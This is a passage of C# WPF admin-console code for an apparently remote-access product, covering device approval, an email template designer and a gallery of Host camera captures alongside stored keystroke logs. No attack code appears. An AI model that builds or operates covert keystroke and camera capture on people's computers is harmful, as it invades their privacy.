        => _ = RunUiActionAsync(() => OverviewApprovePendingButton_ClickCoreAsync(sender, e), "OverviewApprovePendingButton_Click");

    private async Task OverviewApprovePendingButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (OverviewPendingList.SelectedItem is not DeviceDto pending)
            return;
        try
        {
            await _adminVm.ApprovePendingQueueItemAsync(pending);
            OverviewPendingList.UnselectAll();
            OverviewApprovePendingButton.Visibility = Visibility.Collapsed;
            OverviewRejectPendingButton.Visibility = Visibility.Collapsed;
            SyncChromeFromViewModel();
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void OverviewRejectPendingButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => OverviewRejectPendingButton_ClickCoreAsync(sender, e), "OverviewRejectPendingButton_Click");

    private async Task OverviewRejectPendingButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (OverviewPendingList.SelectedItem is not DeviceDto pending)
            return;
        try
        {
            await _adminVm.RejectPendingQueueItemAsync(pending);
            OverviewPendingList.UnselectAll();
            OverviewApprovePendingButton.Visibility = Visibility.Collapsed;
            OverviewRejectPendingButton.Visibility = Visibility.Collapsed;
            SyncChromeFromViewModel();
        }
        catch (OperationCanceledException)
        {
            SetActivityStatus("Computer rejection cancelled.");
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void ApproveSelectedHostButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ApproveSelectedHostButton_ClickCoreAsync(sender, e), "ApproveSelectedHostButton_Click");

    private async Task ApproveSelectedHostButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (DevicesList.SelectedItem is not DeviceDto pending)
            return;
        try
        {
            await _adminVm.ApprovePendingQueueItemAsync(pending);
            _selectedDeviceId = null;
            DevicesList.UnselectAll();
            SyncChromeFromViewModel();
            RefreshSelectedDeviceDetails();
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void RejectSelectedHostButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => RejectSelectedHostButton_ClickCoreAsync(sender, e), "RejectSelectedHostButton_Click");

    private async Task RejectSelectedHostButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (DevicesList.SelectedItem is not DeviceDto pending)
            return;
        try
        {
            await _adminVm.RejectPendingQueueItemAsync(pending);
            _selectedDeviceId = null;
            DevicesList.UnselectAll();
            SyncChromeFromViewModel();
            RefreshSelectedDeviceDetails();
        }
        catch (OperationCanceledException)
        {
            SetActivityStatus("Computer rejection cancelled.");
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void OverviewFundingHistoryButton_Click(object sender, RoutedEventArgs e)
    {
        var window = new FundingHistoryWindow(_adminVm.CreditTransactions, _adminVm.HostCreditBalance)
        {
            Owner = this
        };
        ThemeManager.ApplyTheme(_currentTheme, window.Resources);
        window.ShowDialog();
    }

    private void OverviewManageInvitationsButton_Click(object sender, RoutedEventArgs e)
    {
        NavigateToSection(AdminNavSection.Invitations);
        Dispatcher.BeginInvoke(() =>
        {
            InvitationLinksSection.BringIntoView();
            InvitationLinksGrid.Focus();
        }, DispatcherPriority.Background);
    }

    private async Task EnsureEmailDesignerCoreAsync()
    {
        try
        {
            var webViewData = Path.Combine(ControllerConfigStore.ResolveDataDirectory(), "WebView2", "EmailDesigner");
            Directory.CreateDirectory(webViewData);
            var environment = await CoreWebView2Environment.CreateAsync(userDataFolder: webViewData);
            await EmailDesignerWebView.EnsureCoreWebView2Async(environment);
            EmailDesignerWebView.CoreWebView2.Settings.AreDevToolsEnabled = false;
            EmailDesignerWebView.CoreWebView2.Settings.AreDefaultContextMenusEnabled = true;

            var assets = Path.Combine(AppContext.BaseDirectory, "Assets", "EmailDesigner");
            if (!Directory.Exists(assets))
                throw new DirectoryNotFoundException($"Email designer assets are missing: {assets}");

            EmailDesignerWebView.CoreWebView2.SetVirtualHostNameToFolderMapping(
                "leoaccess.local",
                assets,
                CoreWebView2HostResourceAccessKind.Allow);

            EmailDesignerWebView.CoreWebView2.WebMessageReceived -= EmailDesignerWebView_WebMessageReceived;
            EmailDesignerWebView.CoreWebView2.WebMessageReceived += EmailDesignerWebView_WebMessageReceived;
            EmailDesignerWebView.CoreWebView2.NavigationCompleted += async (_, args) =>
            {
                if (!args.IsSuccess)
                {
                    EmailDesignerLoadingOverlay.Visibility = Visibility.Visible;
                    EmailDesignerLoadingOverlay.Child = new TextBlock
                    {
                        Text = $"The visual email designer page could not be loaded (WebErrorStatus: {args.WebErrorStatus}). Click Reload Designer to retry.",
                        Margin = new Thickness(20),
                        TextWrapping = TextWrapping.Wrap,
                        Foreground = (Brush)FindResource("DangerBrush")
                    };
                    return;
                }

                _emailDesignerReady = true;
                _emailDesignerReadySignal.TrySetResult(true);
                EmailDesignerLoadingOverlay.Visibility = Visibility.Collapsed;
                if (_selectedEmailTemplate is not null)
                    await LoadEmailDesignerTemplateAsync(_selectedEmailTemplate, force: true);
            };

            EmailDesignerWebView.CoreWebView2.Navigate("https://leoaccess.local/index.html");
        }
        catch (Exception ex)
        {
            EmailDesignerLoadingOverlay.Visibility = Visibility.Visible;
            EmailDesignerLoadingOverlay.Child = new TextBlock
            {
                Text = $"The visual email designer is unavailable. Install the Microsoft Edge WebView2 Runtime and reopen Settings.\n\n{ex.Message}",
                Margin = new Thickness(20),
                TextWrapping = TextWrapping.Wrap,
                Foreground = (Brush)FindResource("DangerBrush")
            };
        }
        finally
        {
            if (!_emailDesignerReady)
                _emailDesignerInitTask = null;
        }
    }

    private void EmailDesignerWebView_WebMessageReceived(object? sender, CoreWebView2WebMessageReceivedEventArgs e)
        => _ = RunUiActionAsync(() => EmailDesignerWebView_WebMessageReceivedCoreAsync(sender, e), "EmailDesignerWebView_WebMessageReceived");

    private async Task EmailDesignerWebView_WebMessageReceivedCoreAsync(object? sender, CoreWebView2WebMessageReceivedEventArgs e)
    {
        try
        {
            var rawJson = e.WebMessageAsJson;
            if (string.IsNullOrWhiteSpace(rawJson))
                return;

            using var outerDoc = JsonDocument.Parse(rawJson);
            JsonDocument? unwrappedDoc = null;
            var root = outerDoc.RootElement;
            if (root.ValueKind == JsonValueKind.String)
            {
                var innerJson = root.GetString();
                if (string.IsNullOrWhiteSpace(innerJson))
                    return;
                unwrappedDoc = JsonDocument.Parse(innerJson);
                root = unwrappedDoc.RootElement;
            }

            using (unwrappedDoc)
            {
                if (root.ValueKind != JsonValueKind.Object)
                    return;

                var type = root.TryGetProperty("type", out var typeProperty)
                    ? typeProperty.GetString()
                    : string.Empty;

                switch (type)
                {
                    case "ready":
                        _emailDesignerReady = true;
                        _emailDesignerReadySignal.TrySetResult(true);
                        EmailDesignerLoadingOverlay.Visibility = Visibility.Collapsed;
                        if (_selectedEmailTemplate is not null)
                            await LoadEmailDesignerTemplateAsync(_selectedEmailTemplate);
                        break;
                    case "designLoaded":
                        EmailDesignerLoadingOverlay.Visibility = Visibility.Collapsed;
                        break;
                    case "designError":
                        ShowTemporaryGlobalError(root.TryGetProperty("message", out var message)
                            ? message.GetString()
                            : "The visual email designer reported an error.");
                        break;
                }
            }
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }



    private async Task LoadEmailDesignerTemplateAsync(EmailTemplateDto template, bool force = false)
    {
        if (!force
            && string.Equals(_emailDesignerLoadedTemplateKey, template.Key, StringComparison.Ordinal)
            && _selectedEmailTemplate is not null)
        {
            return;
        }

        if (_emailDesignerLoadingTemplate)
            return;

        _emailDesignerLoadingTemplate = true;
        try
        {
            await EnsureEmailDesignerAsync();
            if (!_emailDesignerReady)
            {
                try
                {
                    await Task.WhenAny(_emailDesignerReadySignal.Task, Task.Delay(TimeSpan.FromSeconds(15)));
                }
                catch { }
            }

            if (!_emailDesignerReady)
                return;

            var html = template.HtmlBody;
            var css = string.Empty;
            var styleMatch = Regex.Match(html, @"<style[^>]*>(?<css>.*?)</style>", RegexOptions.IgnoreCase | RegexOptions.Singleline);
            if (styleMatch.Success)
            {
                css = styleMatch.Groups["css"].Value;
                html = html.Replace(styleMatch.Value, string.Empty, StringComparison.OrdinalIgnoreCase);
            }

            var bodyMatch = Regex.Match(html, @"<body[^>]*>(?<body>.*?)</body>", RegexOptions.IgnoreCase | RegexOptions.Singleline);
            if (bodyMatch.Success)
                html = bodyMatch.Groups["body"].Value;

            object? projectData = null;
            if (!string.IsNullOrWhiteSpace(template.DesignJson))
            {
                try
                {
                    using var designDoc = JsonDocument.Parse(template.DesignJson);
                    projectData = designDoc.RootElement.Clone();
                }
                catch
                {
                    projectData = null;
                }
            }

            var variables = template.Variables
                .GroupBy(v => v.Name, StringComparer.OrdinalIgnoreCase)
                .ToDictionary(g => g.Key, g => g.First().SampleValue, StringComparer.OrdinalIgnoreCase);
            var payload = JsonSerializer.Serialize(new { html, css, projectData, variables });

            // Mark the key before executing script: loadDesign posts a fresh "ready"
            // message from the iframe, and without this guard that message recursively
            // loaded the same design again, causing the continuous designer flicker.
            _emailDesignerLoadedTemplateKey = template.Key;
            _emailDesignerDesignLoadCount++;
            EmailDesignerLoadingOverlay.Visibility = Visibility.Visible;
            try
            {
                await EmailDesignerWebView.ExecuteScriptAsync($"loadDesign({payload});");
            }
            catch (Exception ex)
            {
                _emailDesignerLoadedTemplateKey = null;
                EmailDesignerLoadingOverlay.Child = new TextBlock
                {
                    Text = $"The selected template could not be loaded in the designer.\n\n{ex.Message}",
                    Margin = new Thickness(20),
                    TextWrapping = TextWrapping.Wrap,
                    Foreground = (Brush)FindResource("DangerBrush")
                };
                EmailDesignerLoadingOverlay.Visibility = Visibility.Visible;
                ShowTemporaryGlobalError("The selected email template could not be loaded. Try Restore Default or select another template.");
            }
        }
        finally
        {
            _emailDesignerLoadingTemplate = false;
        }
    }

    private async Task<(string HtmlBody, string DesignJson)> GetEmailDesignerPayloadAsync()

    {

        if (!_emailDesignerReady)

            return (EmailTemplateBodyBox.Text, _selectedEmailTemplate?.DesignJson ?? "{}");



        string result;
        try
        {
            result = await EmailDesignerWebView.ExecuteScriptAsync("getDesignPayload();");
        }
        catch (Exception ex)
        {
            throw new InvalidOperationException($"The email designer could not serialize the current template: {ex.Message}", ex);
        }

        var jsonString = JsonSerializer.Deserialize<string>(result) ?? "{}";

        using var doc = JsonDocument.Parse(jsonString);

        var html = doc.RootElement.TryGetProperty("html", out var htmlElement) ? htmlElement.GetString() ?? string.Empty : string.Empty;

        var css = doc.RootElement.TryGetProperty("css", out var cssElement) ? cssElement.GetString() ?? string.Empty : string.Empty;

        var project = doc.RootElement.TryGetProperty("projectData", out var projectElement)

            ? projectElement.GetRawText()

            : "{}";

        var body = string.IsNullOrWhiteSpace(css)

            ? html

            : $"<style>{css}</style>{html}";

        return (body, project);

    }



    private void EmailDesignerReloadButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => EmailDesignerReloadButton_ClickCoreAsync(sender, e), "EmailDesignerReloadButton_Click");

    private async Task EmailDesignerReloadButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {

        if (_selectedEmailTemplate is not null)
        {
            _emailDesignerLoadedTemplateKey = null;
            await LoadEmailDesignerTemplateAsync(_selectedEmailTemplate, force: true);
        }

    }



    private async Task LoadEmailNotificationsSectionAsync()

    {

        try

        {

            await EnsureEmailDesignerAsync();

            var templates = await _adminVm.LoadEmailTemplatesAsync();

            EmailTemplatesList.ItemsSource = templates;



            if (EmailTemplatesList.SelectedItem is null && templates.Count > 0)

                EmailTemplatesList.SelectedItem = templates[0];

            else if (_selectedEmailTemplateKey.Length > 0)

                SelectEmailTemplateByKey(_selectedEmailTemplateKey);



            await RefreshEmailDeliveriesAsync();

        }

        catch (Exception ex)

        {

            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));

        }

    }



    private async Task ReloadEmailTemplatesAsync(string? selectKey)

    {

        var templates = await _adminVm.LoadEmailTemplatesAsync();

        EmailTemplatesList.ItemsSource = templates;

        var match = templates.FirstOrDefault(

            t => string.Equals(t.Key, selectKey, StringComparison.OrdinalIgnoreCase));

        if (match is not null)

            EmailTemplatesList.SelectedItem = match;

        else if (templates.Count > 0)

            EmailTemplatesList.SelectedItem = templates[0];

    }



    private void SelectEmailTemplateByKey(string key)

    {

        if (EmailTemplatesList.ItemsSource is not IEnumerable<EmailTemplateSummaryDto> templates)

            return;

        var match = templates.FirstOrDefault(

            t => string.Equals(t.Key, key, StringComparison.OrdinalIgnoreCase));

        if (match is not null)

            EmailTemplatesList.SelectedItem = match;

    }



    private void EmailConfigurationDeliveryTabButton_Click(object sender, RoutedEventArgs e)

    {

        EmailConfigurationView.Visibility = Visibility.Visible;

        EmailNotificationsView.Visibility = Visibility.Collapsed;

        EmailConfigurationDeliveryTabButton.Style = (Style)FindResource("PrimaryButtonStyle");

        EmailConfigurationTemplatesTabButton.Style = (Style)FindResource("SecondaryButtonStyle");

    }



    private void EmailConfigurationTemplatesTabButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => EmailConfigurationTemplatesTabButton_ClickCoreAsync(sender, e), "EmailConfigurationTemplatesTabButton_Click");

    private async Task EmailConfigurationTemplatesTabButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {

        EmailConfigurationView.Visibility = Visibility.Collapsed;

        EmailNotificationsView.Visibility = Visibility.Visible;

        EmailConfigurationDeliveryTabButton.Style = (Style)FindResource("SecondaryButtonStyle");

        EmailConfigurationTemplatesTabButton.Style = (Style)FindResource("PrimaryButtonStyle");

        await LoadEmailNotificationsSectionAsync();

    }



    private void EmailTemplatesBackButton_Click(object sender, RoutedEventArgs e)

        => EmailConfigurationDeliveryTabButton_Click(sender, e);



    private Task RefreshEmailTemplatesAsync() => LoadEmailNotificationsSectionAsync();



    private async Task RefreshEmailDeliveriesAsync()

    {

        var logs = await _adminVm.LoadEmailDeliveriesAsync(_selectedEmailTemplateKey, 50);

        EmailDeliveriesList.ItemsSource = logs;

    }



    private void EmailTemplatesList_SelectionChanged(object sender, SelectionChangedEventArgs e)
        => _ = RunUiActionAsync(() => EmailTemplatesList_SelectionChangedCoreAsync(sender, e), "EmailTemplatesList_SelectionChanged");

    private async Task EmailTemplatesList_SelectionChangedCoreAsync(object sender, SelectionChangedEventArgs e)
    {

        if (EmailTemplatesList.SelectedItem is not EmailTemplateSummaryDto summary)
        {
            _emailTemplateSelectionVersion++;
            return;
        }

        if (string.Equals(_selectedEmailTemplateKey, summary.Key, StringComparison.Ordinal)
            && _selectedEmailTemplate is not null)
            return;

        var selectionVersion = ++_emailTemplateSelectionVersion;
        _selectedEmailTemplateKey = summary.Key;

        try
        {
            var template = await _adminVm.GetEmailTemplateAsync(summary.Key);
            if (selectionVersion != _emailTemplateSelectionVersion
                || EmailTemplatesList.SelectedItem is not EmailTemplateSummaryDto currentTemplate
                || !string.Equals(currentTemplate.Key, summary.Key, StringComparison.Ordinal))
            {
                return;
            }
            _selectedEmailTemplate = template;

            EmailTemplateHeaderText.Text = template.Name;

            EmailTemplateUpdatedText.Text =

                $"Last updated {DisplayTime.Format(template.UpdatedAt, "dd/MM/yyyy HH:mm")} by {template.UpdatedByEmail}";

            EmailTemplateMandatoryBadge.Visibility = Visibility.Visible;

            EmailTemplateMandatoryText.Text = template.IsMandatory

                ? "SECURITY / FINANCIAL — ALWAYS ON"

                : "OPTIONAL — CAN BE DISABLED";

            EmailTemplateMandatoryBadge.Background = template.IsMandatory

                ? (Brush)FindResource("WarningBgBrush")

                : (Brush)FindResource("InfoBgBrush");

            EmailTemplateMandatoryBadge.BorderBrush = template.IsMandatory

                ? (Brush)FindResource("WarningBorderBrush")

                : (Brush)FindResource("InfoBorderBrush");

            EmailTemplateMandatoryText.Foreground = template.IsMandatory

                ? (Brush)FindResource("WarningTextBrush")

                : (Brush)FindResource("InfoTextBrush");



            EmailTemplateEnabledCheckBox.IsEnabled = !template.IsMandatory;

            EmailTemplateEnabledCheckBox.IsChecked = template.IsEnabled || template.IsMandatory;

            EmailTemplateSubjectBox.Text = template.Subject;

            EmailTemplateBodyBox.Text = template.HtmlBody;

            EmailTemplateVariablesList.ItemsSource = template.Variables;

            await LoadEmailDesignerTemplateAsync(template);

            EmailTemplateSaveStatusText.Text = string.Empty;

            EmailTemplateTestRecipientBox.Text = _sessionClient.SignedInEmail ?? string.Empty;

            await RefreshEmailDeliveriesAsync();

        }

        catch (Exception ex)

        {

            if (selectionVersion == _emailTemplateSelectionVersion)
                ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));

        }

    }



    private void EmailTemplateEnabledCheckBox_Changed(object sender, RoutedEventArgs e)

    {

        if (_selectedEmailTemplate?.IsMandatory == true)

        {

            EmailTemplateEnabledCheckBox.IsChecked = true;

            EmailTemplateEnabledCheckBox.IsEnabled = false;

        }

    }



    private void InsertEmailVariableButton_Click(object sender, RoutedEventArgs e)

    {

        if (EmailTemplateVariablesList.SelectedItem is not EmailTemplateVariableDto variable)

        {

            ShowTemporaryGlobalError("Select a template variable first.");

            return;

        }



        var insertion = $"{{{{{variable.Name}}}}}";

        _clipboardService.SetText(insertion);

        EmailTemplateSaveStatusText.Text = $"Copied {insertion}. Paste it into the selected text block in the designer.";

    }



    private void PreviewEmailTemplateButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => PreviewEmailTemplateButton_ClickCoreAsync(sender, e), "PreviewEmailTemplateButton_Click");

    private async Task PreviewEmailTemplateButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {

        if (_selectedEmailTemplate is null)

        {

            ShowTemporaryGlobalError("Select an email template first.");

            return;

        }



        PreviewEmailTemplateButton.IsEnabled = false;

        try

        {

            var (htmlBody, _) = await GetEmailDesignerPayloadAsync();

            var preview = await _adminVm.PreviewEmailTemplateAsync(

                _selectedEmailTemplate.Key,

                EmailTemplateSubjectBox.Text,

                htmlBody);

            var window = new EmailPreviewWindow(

                _selectedEmailTemplate.Name,

                preview.Subject,

                preview.HtmlBody)

            {

                Owner = this

            };

            window.ShowDialog();

        }

        catch (Exception ex)

        {

            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));

        }

        finally

        {

            PreviewEmailTemplateButton.IsEnabled = true;

        }

    }



    private void SaveEmailTemplateButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SaveEmailTemplateButton_ClickCoreAsync(sender, e), "SaveEmailTemplateButton_Click");

    private async Task SaveEmailTemplateButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {

        if (_selectedEmailTemplate is null)

        {

            ShowTemporaryGlobalError("Select an email template first.");

            return;

        }



        SaveEmailTemplateButton.IsEnabled = false;

        EmailTemplateSaveStatusText.Text = string.Empty;

        try

        {

            var key = _selectedEmailTemplate.Key;

            var (htmlBody, designJson) = await GetEmailDesignerPayloadAsync();

            var saved = await _adminVm.SaveEmailTemplateAsync(

                key,

                EmailTemplateSubjectBox.Text,

                htmlBody,

                EmailTemplateEnabledCheckBox.IsChecked == true,

                designJson);

            _selectedEmailTemplate = saved;

            _selectedEmailTemplateKey = saved.Key;

            _emailDesignerLoadedTemplateKey = null;
            await ReloadEmailTemplatesAsync(key);
            await LoadEmailDesignerTemplateAsync(saved, force: true);

            EmailTemplateSaveStatusText.Text = "Template saved successfully.";

            SetActivityStatus($"Email template '{key}' saved.");

        }

        catch (Exception ex)

        {

            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));

        }

        finally

        {

            SaveEmailTemplateButton.IsEnabled = true;

        }

    }



    private void RestoreEmailTemplateButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => RestoreEmailTemplateButton_ClickCoreAsync(sender, e), "RestoreEmailTemplateButton_Click");

    private async Task RestoreEmailTemplateButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {

        if (_selectedEmailTemplate is null)

            return;

        if (!_confirmationService.Confirm(

                "Restore Default Email Template",

                $"Restore the default subject and body for '{_selectedEmailTemplate.Name}'? Current custom wording will be replaced.",

                isDestructive: true))

        {

            return;

        }



        RestoreEmailTemplateButton.IsEnabled = false;

        try

        {

            var key = _selectedEmailTemplate.Key;

            var restored = await _adminVm.RestoreDefaultEmailTemplateAsync(key);

            _selectedEmailTemplate = restored;

            _selectedEmailTemplateKey = restored.Key;

            _emailDesignerLoadedTemplateKey = null;
            await ReloadEmailTemplatesAsync(key);
            await LoadEmailDesignerTemplateAsync(restored, force: true);

            EmailTemplateSaveStatusText.Text = "Default template restored.";

            SetActivityStatus($"Default email template '{key}' restored.");

        }

        catch (Exception ex)

        {

            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));

        }

        finally

        {

            RestoreEmailTemplateButton.IsEnabled = true;

        }

    }



    private void SendEmailTemplateTestButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SendEmailTemplateTestButton_ClickCoreAsync(sender, e), "SendEmailTemplateTestButton_Click");

    private async Task SendEmailTemplateTestButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {

        if (_selectedEmailTemplate is null)

        {

            ShowTemporaryGlobalError("Select an email template first.");

            return;

        }



        var recipient = EmailTemplateTestRecipientBox.Text.Trim();

        if (string.IsNullOrWhiteSpace(recipient))

        {

            ShowTemporaryGlobalError("Enter a recipient email address for the test.");

            return;

        }



        SendEmailTemplateTestButton.IsEnabled = false;

        EmailTemplateTestStatusText.Text = "Sending test through the configured SMTP provider...";

        try

        {

            var (htmlBody, _) = await GetEmailDesignerPayloadAsync();

            var result = await _adminVm.SendEmailTemplateTestAsync(

                _selectedEmailTemplate.Key,

                recipient,

                EmailTemplateSubjectBox.Text,

                htmlBody);

            EmailTemplateTestStatusText.Text = result.Accepted

                ? $"Accepted by the Brevo SMTP relay for {result.RecipientEmail}. Check the mailbox and the delivery log."

                : $"Test failed: {result.ErrorMessage}";

            EmailTemplateTestStatusText.Foreground = result.Accepted

                ? (Brush)FindResource("SuccessBrush")

                : (Brush)FindResource("DangerBrush");

            await RefreshEmailDeliveriesAsync();

        }

        catch (Exception ex)

        {

            EmailTemplateTestStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);

            EmailTemplateTestStatusText.Foreground = (Brush)FindResource("DangerBrush");

        }

        finally

        {

            SendEmailTemplateTestButton.IsEnabled = true;

        }

    }



    private void SettingsUserProfileButton_Click(object sender, RoutedEventArgs e) => NavigateToSection(AdminNavSection.Profile);

    private void ProfileBackToSettingsButton_Click(object sender, RoutedEventArgs e)
    {
        if (!ConfirmDiscardProfileChanges())
            return;
        GoBackOr(AdminNavSection.Settings);
    }

    private void RefreshGallery(string? preferredGalleryPath = null, int? preferredGalleryIndex = null) =>
        _ = RefreshGalleryAsync(preferredGalleryPath, preferredGalleryIndex);

    private async Task RefreshGalleryAsync(string? preferredGalleryPath = null, int? preferredGalleryIndex = null)
    {
        if (GalleryItemsList is null || _refreshingGallery)
            return;
        var previousPath = (GalleryItemsList.SelectedItem as GalleryItem)?.FilePath;
        var previousIndex = GalleryItemsList.SelectedIndex;
        _refreshingGallery = true;
        try
        {
        // The service is already partitioned by the signed-in AccountCode. The optional Host
        // filter makes the per-Host Gallery button open only that Host's captures, including
        // files written before a rename or re-enrolment created a new device id.
        IReadOnlyList<GalleryItem> allItems;
        if (_galleryHostFilterId is Guid hostId)
        {
            allItems = await _galleryService.ListByHostsAsync(
                _hostIdentities.GetAliasIds(hostId),
                _hostIdentities.GetAliasNames(hostId, _galleryHostFilter),
                cancellationToken: CancellationToken.None);
        }
        else if (!string.IsNullOrWhiteSpace(_galleryHostFilter))
        {
            allItems = await _galleryService.ListByHostsAsync(
                null,
                _hostIdentities.GetAliasNames(Guid.Empty, _galleryHostFilter),
                cancellationToken: CancellationToken.None);
        }
        else
        {
            allItems = await _galleryService.ListAsync(
                null,
                null,
                cancellationToken: CancellationToken.None);
        }

        allItems = allItems
            .Select(item =>
            {
                var canonical = _hostIdentities.Resolve(item.HostId, item.HostName);
                return string.Equals(canonical.HostName, item.HostName, StringComparison.Ordinal)
                    ? item
                    : item.WithHostName(canonical.HostName);
            })
            .ToList();

        var search = GallerySearchBox?.Text?.Trim();
        var items = allItems
            .Where(i => string.IsNullOrWhiteSpace(search)
                || i.FileName.Contains(search, StringComparison.OrdinalIgnoreCase)
                || i.HostName.Contains(search, StringComparison.OrdinalIgnoreCase)
                || i.DisplayDate.Contains(search, StringComparison.OrdinalIgnoreCase))
            .ToList();
        GalleryItemsList.ItemsSource = items;
        var targetPath = preferredGalleryPath ?? previousPath;
        var restored = string.IsNullOrWhiteSpace(targetPath)
            ? null
            : items.FirstOrDefault(item => string.Equals(item.FilePath, targetPath, StringComparison.OrdinalIgnoreCase));
        if (restored is not null)
        {
            GalleryItemsList.SelectedItem = restored;
        }
        else if (preferredGalleryIndex is not null)
        {
            // The renamed/selected file no longer exists. Clear instead of jumping
            // to an unrelated neighbour by index.
            GalleryItemsList.SelectedItem = null;
        }

        var protectionNote = string.Empty;
        if (_fileProtection.IsGlobalEnabled)
        {
            protectionNote = _fileProtection.IsGlobalUnlocked
                ? " Files are unlocked for this session."
                : " Files are locked; open Files to enter the PIN.";
        }
        else if (_galleryHostFilter is not null)
        {
            var protection = _fileProtection.GetStatus(
                _galleryHostFilterId ?? Guid.Empty, _galleryHostFilter);
            if (protection.Configured)
            {
                protectionNote = protection.Unlocked
                    ? " Protected files: unlocked for this Windows user."
                    : " Protected files: locked; open Files to enter the PIN.";
            }
        }
        GalleryStatusText.Text = items.Count == 0
            ? _galleryHostFilter is null
                ? "No saved photos or videos for this account yet. Open a Host camera, take a photo or record a video."
                : $"No saved photos or videos for {_galleryHostFilter} yet.{protectionNote}"
            : _galleryHostFilter is null
                ? $"{items.Count} saved item(s) in {_galleryService.Root}.{protectionNote}"
                : $"{items.Count} saved item(s) for {_galleryHostFilter} in {_galleryService.Root}.{protectionNote}";
        }
        catch (Exception ex)
        {
            GalleryStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
        finally
        {
            _refreshingGallery = false;
            UpdateGalleryOpenFolderButtonState();
        }
    }

    private void GalleryRefreshButton_Click(object sender, RoutedEventArgs e)
    {
        RefreshFilesHostDropdown();
        RefreshGallery();
        SetActivityStatus("Refreshed gallery files.");
    }

    private void GallerySearchBox_TextChanged(object sender, TextChangedEventArgs e) => RefreshGallery();

    private void GalleryOpenFolderButton_Click(object sender, RoutedEventArgs e)
    {
        var selected = GalleryItemsList.SelectedItems.OfType<GalleryItem>().ToList();
        var hostKeys = selected.Select(GalleryHostKey).Distinct(StringComparer.OrdinalIgnoreCase).ToList();
        if (hostKeys.Count > 1)
        {
            GalleryStatusText.Text = "Select files from a single host to open its folder.";
            GalleryStatusText.Foreground = (Brush)FindResource("DangerBrush");
            return;
        }

        if (_fileProtection.IsGlobalEnabled)
        {
            if (!EnsureFilesUnlocked())
                return;
            var unlocked = _galleryService.DecryptAllFiles();
            var unlockedKeylogs = _localKeylogs.DecryptAllExisting(_galleryService.AccountCode);
            if (unlocked.Failed + unlockedKeylogs.Failed > 0)
            {
                GalleryStatusText.Text = $"{unlocked.Message} {unlockedKeylogs.Message}";
                GalleryStatusText.Foreground = (Brush)FindResource("DangerBrush");
                return;
            }
        }

        string folder;
        if (selected.Count > 0)
        {
            folder = _galleryService.FolderForHost(selected[0].HostId, selected[0].HostName);
        }
        else if (_galleryHostFilterId is not null || !string.IsNullOrWhiteSpace(_galleryHostFilter))
        {
            folder = _galleryService.FolderForHost(_galleryHostFilterId ?? Guid.Empty, _galleryHostFilter ?? string.Empty);
        }
        else
        {
            folder = _galleryService.OpenFolder(null);
        }

        Directory.CreateDirectory(folder);
        System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(folder) { UseShellExecute = true });
    }

    private static string GalleryHostKey(GalleryItem item) =>
        item.HostId != Guid.Empty
            ? "id:" + item.HostId.ToString("N")
            : "name:" + (item.HostName ?? string.Empty).Trim();

    private void UpdateGalleryOpenFolderButtonState()
    {
        if (GalleryOpenFolderButton is null)
            return;

        var selected = GalleryItemsList.SelectedItems.OfType<GalleryItem>().ToList();
        var hostCount = selected.Select(GalleryHostKey).Distinct(StringComparer.OrdinalIgnoreCase).Count();
        var multiHost = hostCount > 1;
        GalleryOpenFolderButton.IsEnabled = !multiHost;
        GalleryOpenFolderButton.ToolTip = multiHost
            ? "Select files from a single host to open its folder"
            : selected.Count > 0
                ? "Open the selected Host's Gallery folder"
                : _galleryHostFilterId is not null || !string.IsNullOrWhiteSpace(_galleryHostFilter)
                    ? "Open the selected Host's Gallery folder"
                    : "Open the account Hosts folder";
    }

    private bool _suppressFileEncryptionUi;
    private bool _fileEncryptionSetupPending;

    private void LockFilesForSessionEnd()
    {
        if (_fileProtection.IsGlobalEnabled)
        {
            try
            {
                _galleryService.ProtectAllExistingFiles();
                _localKeylogs.ProtectAllExisting(_galleryService.AccountCode);
            }
            catch
            {
                // Best effort: the PIN still gates the in-app Files view next session.
            }
        }
        _fileProtection.LockGlobal();
        SyncFileEncryptionUi();
    }

    private void SyncFileEncryptionUi()
    {
        if (FileEncryptionToggle is null)
            return;
        _suppressFileEncryptionUi = true;
        try
        {
            var configured = _fileProtection.IsGlobalConfigured;
            var enabled = _fileProtection.IsGlobalEnabled;
            var unlocked = _fileProtection.IsGlobalUnlocked;
